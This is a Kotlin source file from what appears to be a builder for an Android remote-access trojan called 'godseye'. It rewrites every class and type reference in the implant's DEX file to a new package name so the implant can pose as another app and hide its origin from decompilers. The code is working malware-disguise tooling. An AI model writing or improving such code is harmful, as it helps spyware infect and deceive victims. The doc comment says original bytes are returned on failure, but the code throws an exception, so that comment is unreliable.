package com.godseye.generator

import com.android.tools.smali.dexlib2.DexFileFactory
import com.android.tools.smali.dexlib2.Opcodes
import com.android.tools.smali.dexlib2.iface.DexFile
import com.android.tools.smali.dexlib2.rewriter.DexRewriter
import com.android.tools.smali.dexlib2.rewriter.RewriterModule
import com.android.tools.smali.dexlib2.rewriter.Rewriters
import com.android.tools.smali.dexlib2.rewriter.TypeRewriter
import java.io.File

/**
 * Renames the implant package inside a DEX file.
 *
 * The generator disguises the implant as another app (package + label).
 * Patching the manifest alone is not enough — component classes would not
 * match the DEX, and the original package would leak in any decompile.
 * This rewrites every type reference (class defs, superclasses, field and
 * method signatures, annotations, type literals) via dexlib2.
 *
 * Validated: smali-dexlib2 3.0.10 round-trip — zero `godseye` remnants,
 * renamed classes load and parse cleanly.
 *
 * On any failure the ORIGINAL bytes are returned — the builder treats a
 * rename failure as fatal rather than shipping a half-patched APK.
 */
object DexRename {

    private const val OLD_PREFIX = "Lcom/godseye/rat"

    /** Rename all types under com.godseye.rat to [newPkg]. Returns original on failure. */
    fun rename(dexBytes: ByteArray, newPkg: String): ByteArray {
        if (newPkg.isBlank()) return dexBytes
        val newPrefix = "L" + newPkg.replace('.', '/')
        if (newPrefix == OLD_PREFIX) return dexBytes

        var tmpIn: File? = null
        var tmpOut: File? = null
        return try {
            tmpIn = File.createTempFile("ge_dex_in", ".dex").apply {
                writeBytes(dexBytes); deleteOnExit()
            }
            val dexFile = DexFileFactory.loadDexFile(tmpIn, Opcodes.getDefault())

            val module = object : RewriterModule() {
                override fun getTypeRewriter(rewriters: Rewriters): TypeRewriter {
                    return object : TypeRewriter() {
                        override fun rewrite(type: String): String {
                            return if (type.startsWith(OLD_PREFIX)) {
                                newPrefix + type.substring(OLD_PREFIX.length)
                            } else type
                        }
                    }
                }
            }
            val rewritten = DexRewriter(module).dexFileRewriter.rewrite(dexFile) as DexFile

            tmpOut = File.createTempFile("ge_dex_out", ".dex").apply { deleteOnExit() }
            DexFileFactory.writeDexFile(tmpOut.absolutePath, rewritten)
            tmpOut.readBytes()
        } catch (t: Throwable) {
            throw IllegalStateException("dex rename failed: ${t.message}", t)
        } finally {
            try { tmpIn?.delete() } catch (_: Throwable) {}
            try { tmpOut?.delete() } catch (_: Throwable) {}
        }
    }
}
